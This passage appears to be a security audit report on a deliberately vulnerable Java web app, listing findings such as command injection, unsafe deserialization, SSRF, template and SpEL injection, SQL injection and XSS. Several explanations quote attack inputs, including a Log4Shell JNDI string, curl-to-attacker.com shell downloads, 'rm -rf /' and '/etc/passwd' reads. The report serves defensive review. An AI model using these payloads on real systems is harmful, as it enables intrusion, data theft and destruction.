
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure RMI service configuration (unauthenticated remote code execution risk)
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry is created on port 1099 without any authentication or security manager. Java RMI is notoriously vulnerable to deserialization attacks (e.g., via `java.rmi.server.codebase` or gadget chains like ysoserial). An attacker can connect to the registry, enumerate bound objects, and potentially trigger remote code execution by sending malicious serialized objects to the RMI endpoint. The `UnicastRemoteObject.exportObject` with port 0 also exposes the object on a random port without any access control. This is a classic insecure RMI configuration that has been exploited in many real-world attacks (e.g., CVE-2013-2186, various WebLogic/JBoss RMI exploits). The service should be protected with authentication, SSL, and a security manager, or disabled entirely if not needed.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection in `/codeinject` endpoint
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` parameter is directly concatenated into a shell command executed via `sh -c`. An attacker can inject arbitrary commands by appending shell metacharacters (e.g., `;`, `&&`, `|`). For example, requesting `/codeinject?filepath=/tmp;cat /etc/passwd` executes `ls -la /tmp;cat /etc/passwd`, allowing full command execution with the application's privileges. This is a classic OS command injection vulnerability.

---

### [CRITICAL] OS Command Injection in `/codeinject/host` endpoint
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` HTTP header is user-controlled and directly concatenated into a `curl` command executed via `sh -c`. An attacker can set the `Host` header to something like `hacked by joychou;cat /etc/passwd`, causing the shell to execute `curl hacked by joychou;cat /etc/passwd`. This results in arbitrary command execution. The header is trivially modifiable by any client, making this a critical remote code execution vulnerability.

---

### [HIGH] OS Command Injection in `/codeinject/sec` endpoint (filter bypass)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: While this endpoint attempts to filter the input via `SecurityUtil.cmdFilter`, the filtered result is still concatenated into a shell command. If the filter is incomplete or can be bypassed (e.g., via newline characters, backticks, or other shell metacharacters not covered by the filter), command injection remains possible. Even if the filter blocks common characters, the reliance on blacklisting is inherently fragile. The vulnerability is the same as the first endpoint, but with a potentially bypassable filter, making it a high-severity issue.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected CORS Origin Trust (CORS Misconfiguration)
- **File**: `src/main/java/org/joychou/controller/Cors.java:27-30`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The application reflects any `Origin` header value in the `Access-Control-Allow-Origin` response header while also setting `Access-Control-Allow-Credentials: true`. An attacker can craft a malicious website that sends a request with `Origin: https://evil.com`. The browser will allow the malicious site to read the response (which contains sensitive user data) because the CORS policy trusts any origin and permits credentials. This enables cross-origin data theft (e.g., reading the user's private info returned by this endpoint) when the victim visits the attacker's page while authenticated.

### [MEDIUM] Null Origin Accepted with Credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:104-115`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: The `Origin` header can be sent as the literal string `"null"` (e.g., from sandboxed iframes or `data:` URIs). The check `origin != null` only rejects Java `null`, not the string `"null"`. If `SecurityUtil.checkURL("null")` returns a non-null value (or if the whitelist logic doesn't explicitly block it), the server will reflect `Origin: null` and allow credentials. An attacker can host a sandboxed iframe or use a `data:` URI to make cross-origin requests with `Origin: null`, potentially reading sensitive responses if the whitelist permits this value.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java Deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMeVul` endpoint reads a Base64-encoded cookie value and directly deserializes it using `ObjectInputStream.readObject()` without any validation or filtering. An attacker can craft a malicious serialized object (e.g., using ysoserial with CommonsCollections gadget) and Base64-encode it into the `rememberMe` cookie. When the server deserializes it, arbitrary code execution occurs on the server. This is a classic, trivially exploitable RCE vulnerability.

### [HIGH] Unsafe Deserialization with Incomplete Blacklist Bypass
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The `rememberMeBlackClassCheck` endpoint attempts to mitigate deserialization attacks using a blacklist (`AntObjectInputStream`). However, blacklist-based deserialization defenses are inherently incomplete and can be bypassed with alternative gadget chains not covered by the blacklist (e.g., other libraries or newer gadget classes). If the blacklist is not comprehensive, an attacker can still achieve RCE. The endpoint also leaks the exception message (`e.toString()`) to the response, which can aid attackers in fingerprinting the environment.

### [HIGH] Insecure Jackson Polymorphic Deserialization (Default Typing)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `/jackson` endpoint enables Jackson's default typing and deserializes user-controlled `payload` into `Object.class`. This allows polymorphic deserialization, which can be exploited with gadget chains (e.g., JNDI injection via `JndiRealmFactory` as shown in the commented payload) to achieve RCE or SSRF. The endpoint accepts arbitrary JSON from the `payload` request parameter without any allowlist of safe classes, making it directly exploitable.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson Deserialization RCE (autoType bypass)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The application passes unvalidated, attacker-controlled POST body directly to `JSON.parseObject()`. Fastjson versions prior to 1.2.83 (and many later versions without proper autoType/safeMode configuration) allow deserialization gadgets such as `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` to achieve remote code execution. The `main` method in the same file demonstrates a working exploit payload that executes `open -a Calculator` via bytecode injection. An attacker can send a crafted JSON payload with `@type` to trigger arbitrary command execution on the server, leading to full system compromise. No input validation, allowlist, or safeMode is applied before deserialization.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path Traversal in File Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` and `:144`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
and
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `getOriginalFilename()` method returns the filename as provided by the client, which can include path traversal sequences like `../../etc/cron.d/evil`. The code concatenates this directly with the upload folder path without sanitization. An attacker can upload a file to an arbitrary location on the server filesystem (e.g., overwriting system files, writing to web root, or creating cron jobs), leading to remote code execution or system compromise.

### [HIGH] Arbitrary File Upload (Unrestricted Upload)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50-74`
- **CWE**: CWE-434
- **Evidence**:
```java
@PostMapping("/upload")
public String singleFileUpload(@RequestParam("file") MultipartFile file,
                               RedirectAttributes redirectAttributes) {
    ...
    byte[] bytes = file.getBytes();
    Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
    Files.write(path, bytes);
```
- **Explanation**: The `/upload` endpoint accepts any file type without any validation of extension, MIME type, or content. An attacker can upload a web shell (e.g., `.jsp`, `.php`, `.html`) to the server. If the upload directory is accessible via the web server, this leads to remote code execution or stored XSS.

### [MEDIUM] Stored XSS via Uploaded HTML/SVG Files
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:82-155`
- **CWE**: CWE-79
- **Evidence**:
```java
String[] mimeTypeBlackList = {
        "text/html",
        "text/javascript",
        ...
};
...
if (SecurityUtil.replaceSpecialStr(mimeType).toLowerCase().contains(blackMimeType)) {
```
- **Explanation**: The MIME type blacklist is incomplete and can be bypassed. An attacker can upload an SVG file (which is not in the blacklist) containing JavaScript. The `isImage()` check using `ImageIO.read()` may pass for SVG files (depending on the ImageIO implementation) or can be bypassed with polyglot files. If the uploaded file is served from the same origin, the embedded JavaScript executes in the victim's browser, leading to stored XSS. Additionally, the blacklist approach is inherently flawed as MIME types can be spoofed.

### [MEDIUM] Insecure File Deletion (Arbitrary File Deletion)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:157-166`
- **CWE**: CWE-22
- **Evidence**:
```java
private void deleteFile(String filePath) {
    File delFile = new File(filePath);
    if(delFile.isFile() && delFile.exists()) {
        if (delFile.delete()) {
```
- **Explanation**: The `deleteFile()` method is called with `filePath` constructed from user-controlled `fileName` (via `UPLOADED_FOLDER + fileName`). If an attacker can control the filename to include path traversal (e.g., `../../etc/passwd`), the `deleteFile()` method will attempt to delete arbitrary files on the system. While the `isFile()` check limits this to existing files, an attacker can still delete critical system files if they know the path, causing denial of service.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT Algorithm Confusion / None Algorithm Attack
- **File**: `src/main/java/org/joychou/controller/Jwt.java:59-61`
- **CWE**: CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
@GetMapping("/getName")
public String getNickname(@CookieValue(COOKIE_NAME) String user_cookie) {
    String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
    return "Current jwt user is " + nickname;
}
```
- **Explanation**: The `getNickname` endpoint directly trusts the JWT token from the `USER_COOKIE` cookie without verifying the token's signature algorithm. If `JwtUtils.getNicknameByJavaJwt` does not enforce a strict algorithm allowlist (e.g., only HS256 with a known secret), an attacker can forge a JWT with the `alg` header set to `none` or use an algorithm confusion attack (e.g., RS256→HS256) to bypass signature verification. This would allow an attacker to set an arbitrary `nickname` claim and impersonate any user. The impact is authentication bypass and potential privilege escalation if the nickname is used for authorization decisions. The code also lacks explicit validation that the token was issued by the application (e.g., checking `iss` or `aud` claims).

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell - Remote Code Execution via JNDI Injection (CVE-2021-44228)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502 (Insecure Deserialization) / CWE-917 (Improper Neutralization of Special Elements used in an Expression Language)
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is passed directly to `logger.error()`. If the application uses a vulnerable version of Log4j 2 (before 2.15.0), an attacker can send a crafted string like `${jndi:ldap://attacker.com/exploit}` in the `token` parameter. Log4j will interpret the JNDI lookup, causing the application to make an LDAP request to the attacker-controlled server, which can return a malicious Java class that gets deserialized and executed on the server, leading to full remote code execution. This is the well-known Log4Shell vulnerability. The code comment even acknowledges the vulnerability and suggests updating Log4j, but the vulnerable code remains. The `main` method also demonstrates the same issue with a hardcoded payload.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal leading to arbitrary file read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25-26, 43-46`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `/path_traversal/vul` endpoint directly passes the user-controlled `filepath` parameter to `getImgBase64()`, which constructs a `File` object and reads its contents without any validation or sanitization. An attacker can supply a path like `../../../../etc/passwd` (as shown in the comment) or an absolute path to read arbitrary files from the server's filesystem. The file content is returned Base64-encoded, allowing exfiltration of sensitive files (e.g., `/etc/passwd`, application configs, credentials). The `/path_traversal/sec` endpoint uses `SecurityUtil.pathFilter()` for protection, but the vulnerable endpoint lacks this check.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress Expression Injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to QLExpress's `execute()` method without any sanitization or security restrictions. QLExpress is a powerful expression engine that supports arbitrary Java code execution. An attacker can send a crafted expression to achieve Remote Code Execution (RCE). For example, the comment in the code itself demonstrates how to load and instantiate a remote class:
  ```
  classLoader = new java.net.URLClassLoader([new java.net.URL("http://attacker.com/")]);
  classLoader.loadClass('Evil').newInstance();
  ```
  This allows an attacker to execute arbitrary system commands, read/write files, or perform any other Java operation on the server. The `sec` endpoint shows the intended mitigation (using `setForbidInvokeSecurityRiskMethods(true)` and `addSecureMethod`), but the `vuln1` endpoint completely lacks these protections. This is a critical vulnerability that leads to full server compromise.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection in CommandExec endpoint
- **File**: `src/main/java/org/joychou/controller/Rce.java:31-36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` parameter is taken directly from the HTTP request and passed to `Runtime.exec()` without any validation or sanitization. An attacker can inject arbitrary OS commands by sending a crafted request such as `/rce/runtime/exec?cmd=whoami;cat /etc/passwd`. This allows full remote code execution with the privileges of the application server.

### [CRITICAL] OS Command Injection in ProcessBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/Rce.java:63-69`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/ProcessBuilder")
public String processBuilder(String cmd) {
    ...
    String[] arrCmd = {"/bin/sh", "-c", cmd};
    ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The `cmd` parameter is passed directly to `/bin/sh -c`, allowing arbitrary command execution. An attacker can exploit this by sending a request like `/rce/ProcessBuilder?cmd=id;rm -rf /`. This is a critical remote code execution vulnerability.

### [CRITICAL] Remote Code Execution via JavaScript Engine (Nashorn)
- **File**: `src/main/java/org/joychou/controller/Rce.java:95-100`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("/jscmd")
public void jsEngine(String jsurl) throws Exception{
    ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
    Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
    String cmd = String.format("load(\"%s\")", jsurl);
    engine.eval(cmd, bindings);
}
```
- **Explanation**: The `jsurl` parameter is used to load and execute arbitrary JavaScript code from a remote URL. An attacker can host a malicious JavaScript file that calls `java.lang.Runtime.getRuntime().exec()` to execute arbitrary system commands. This is a critical SSRF-to-RCE vulnerability.

### [CRITICAL] Insecure Deserialization via SnakeYAML
- **File**: `src/main/java/org/joychou/controller/Rce.java:111-113`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: The `content` parameter is deserialized using SnakeYAML's default constructor, which allows arbitrary object instantiation. An attacker can craft a YAML payload (e.g., using `!!javax.script.ScriptEngineManager` with a malicious URLClassLoader) to achieve remote code execution. This is a critical insecure deserialization vulnerability.

### [CRITICAL] Remote Code Execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:127-129`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` parameter is directly evaluated as Groovy code. An attacker can send arbitrary Groovy expressions (e.g., `"whoami".execute().text`) to execute system commands. This is a critical remote code execution vulnerability.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection in JDBC statement concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
Statement statement = con.createStatement();
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is directly concatenated into a SQL query and executed via `Statement`. An attacker can inject arbitrary SQL by sending a payload like `' OR '1'='1` or `' UNION SELECT ...` to bypass authentication, extract sensitive data, or modify/delete database records. The endpoint `/sqli/jdbc/vuln` is publicly accessible.

### [CRITICAL] SQL Injection in PreparedStatement with concatenated SQL
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is built by concatenating the user-controlled `username` parameter before preparing the statement. This defeats the purpose of parameterized queries and allows the same SQL injection as a plain `Statement`. The endpoint `/sqli/jdbc/ps/vuln` is vulnerable.

### [HIGH] SQL Injection in MyBatis mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The `username` parameter is passed to the MyBatis mapper method `findByUserNameVuln01`. If the corresponding XML mapper uses `${username}` (string substitution) instead of `#{username}` (parameterized), it is vulnerable to SQL injection. The endpoint is publicly accessible and can be exploited to extract or manipulate database data.

### [HIGH] SQL Injection in MyBatis mapper (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Similar to vuln01, the `username` parameter is passed to `findByUserNameVuln02`. If the mapper uses `${username}` in a LIKE clause, it is vulnerable to SQL injection. The endpoint is publicly accessible.

### [HIGH] SQL Injection in ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is passed to `findByUserNameVuln03`, which likely uses `${sort}` in an ORDER BY clause. This allows an attacker to inject SQL, e.g., `id desc--` to alter the query logic or perform blind SQL injection. The endpoint is publicly accessible.

## src/main/java/org/joychou/controller/SSRF.java

### [HIGH] Server-Side Request Forgery (SSRF) in multiple endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45-47, 88-90, 266-268, 277-290, 298-301, 308-315`
- **CWE**: CWE-918
- **Evidence**:
```java
// Line 45-47
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}

// Line 88-90
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}

// Line 266-268
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}

// Line 277-290
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}

// Line 298-301
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}

// Line 308-315
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: Multiple endpoints accept a user-controlled `url` parameter and pass it directly to HTTP client libraries without any SSRF protection (no protocol restriction, no IP/domain blacklisting, no redirect handling). An attacker can exploit these endpoints to:
  1. Access internal services (e.g., `http://169.254.169.254/latest/meta-data/` for cloud metadata, `http://localhost:8080/admin`, `http://192.168.1.1/`).
  2. Read local files using `file:///etc/passwd` (in `URLConnectionVuln`).
  3. Scan internal network ports.
  4. The `DnsRebind` endpoint explicitly disables DNS caching and only checks the URL before the request, making it vulnerable to DNS rebinding attacks that bypass the SSRF check.

### [HIGH] SSRF via file protocol in openStream endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    int length;
    byte[] bytes = new byte[1024];
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
    while ((length = inputStream.read(bytes)) > 0) {
        outputStream.write(bytes, 0, length);
    }
    ...
}
```
- **Explanation**: The `openStream` endpoint directly opens a stream from a user-supplied URL without any validation. An attacker can use the `file://` protocol to read arbitrary local files (e.g., `file:///etc/passwd`, `file:///etc/shadow`) and have their contents returned in the HTTP response. This is a critical information disclosure vulnerability.

### [MEDIUM] SSRF via redirect bypass in secured endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:50-67, 74-84, 97-107, 153-165, 168-180, 187-199, 207-219, 226-238, 246-258`
- **CWE**: CWE-918
- **Evidence**:
```java
// Example from URLConnectionSec
@GetMapping("/urlConnection/sec")
public String URLConnectionSec(String url) {
    // Decline not http/https protocol
    if (!SecurityUtil.isHttp(url)) {
        return "[-] SSRF check failed";
    }
    try {
        SecurityUtil.startSSRFHook();
        return HttpUtils.URLConnection(url);
    } catch (SSRFException | IOException e) {
        return e.getMessage();
    } finally {
        SecurityUtil.stopSSRFHook();
    }
}
```
- **Explanation**: While these endpoints use `SecurityUtil.startSSRFHook()` and `SecurityUtil.isHttp()` for protection, the underlying HTTP clients (e.g., `HttpUtils.URLConnection`, `HttpUtils.request`, `HttpUtils.httpClient`) follow redirects by default (as noted in the code comments). An attacker can bypass the SSRF protection by providing a URL that redirects to an internal address (e.g., `http://attacker.com/redirect?to=http://169.254.169.254/`). The initial URL passes the SSRF check, but the redirect target is not re-validated, allowing access to internal resources.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) via Velocity template
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    VelocityContext context = new VelocityContext();
    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate()` without any sanitization or validation. Velocity templates support arbitrary Java code execution through reflection. An attacker can craft a payload like `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")` to execute arbitrary OS commands on the server. This leads to full remote code execution (RCE), allowing the attacker to compromise the host, steal data, or pivot to internal networks. The vulnerability is trivially exploitable via a simple GET request to `/ssti/velocity?template=<payload>`.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The `value` parameter is directly passed to `SpelExpressionParser.parseExpression()` without any sanitization or context restriction. An attacker can craft a SpEL expression such as `T(java.lang.Runtime).getRuntime().exec("curl attacker.com/shell.sh")` to achieve arbitrary command execution on the server. Since the default `StandardEvaluationContext` is used, all Java classes and static methods are accessible, enabling full RCE. This is a classic SpEL injection vulnerability.

### [CRITICAL] SpEL Injection via TemplateParserContext leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-41`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language)
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: This endpoint uses `TemplateParserContext` which allows expressions wrapped in `#{}` to be evaluated. The `StandardEvaluationContext` is explicitly created, granting full access to Java runtime classes. An attacker can submit `#{T(java.lang.Runtime).getRuntime().exec('curl attacker.com/shell.sh')}` to execute arbitrary system commands. The use of `StandardEvaluationContext` (instead of the safer `SimpleEvaluationContext`) makes this endpoint critically vulnerable to RCE.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via unvalidated `url` parameter
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` parameter is directly concatenated into a Spring `redirect:` view. An attacker can supply `url=https://evil.com` (or `//evil.com`, `https://evil.com/%2f..` etc.) to redirect victims to an external malicious site. This enables phishing, credential theft, or malware distribution. The same flaw exists in `setHeader` (line 45) and `sendRedirect` (line 56), which also use unvalidated user input in the `Location` header.

### [HIGH] Open Redirect in `setHeader` and `sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45,56`
- **CWE**: CWE-601
- **Evidence**:
```java
response.setHeader("Location", url);   // line 45
response.sendRedirect(url);            // line 56
```
- **Explanation**: Both endpoints take the `url` request parameter and use it directly in HTTP redirect responses without any validation. An attacker can craft a URL like `http://evil.com` or `//evil.com` to redirect users to arbitrary external domains. This is a classic open redirect vulnerability exploitable for phishing and session token theft. The `/sendRedirect/sec` endpoint (line 86) attempts to mitigate this via `SecurityUtil.checkURL`, but the other three endpoints lack any protection.

### [MEDIUM] Path Traversal / Open Redirect via `forward` endpoint
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-22
- **Evidence**:
```java
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
rd.forward(request, response);
```
- **Explanation**: The `url` parameter is passed directly to `getRequestDispatcher()`. While this is intended for internal forwards, an attacker can supply paths like `../../WEB-INF/web.xml` or `//evil.com` (depending on container behavior) to access internal resources or perform an open redirect via forward. Although the comment claims it is "safe", the lack of validation allows path traversal to internal files or SSRF-like access to internal endpoints. This can leak sensitive configuration or bypass access controls.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `reflect` endpoint directly returns the user-controlled `xss` request parameter as the HTTP response body without any encoding or sanitization. An attacker can craft a URL like `http://localhost:8080/xss/reflect?xss=<script>alert(document.cookie)</script>` and trick a victim into clicking it. Since the response is returned with `@ResponseBody` (Content-Type defaults to `text/html`), the browser will execute the injected script in the victim's session, enabling session hijacking, credential theft, or arbitrary actions on behalf of the user.

### [HIGH] Stored XSS via cookie injection and retrieval
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-45` and `src/main/java/org/joychou/controller/XSS.java:57-59`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
...
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
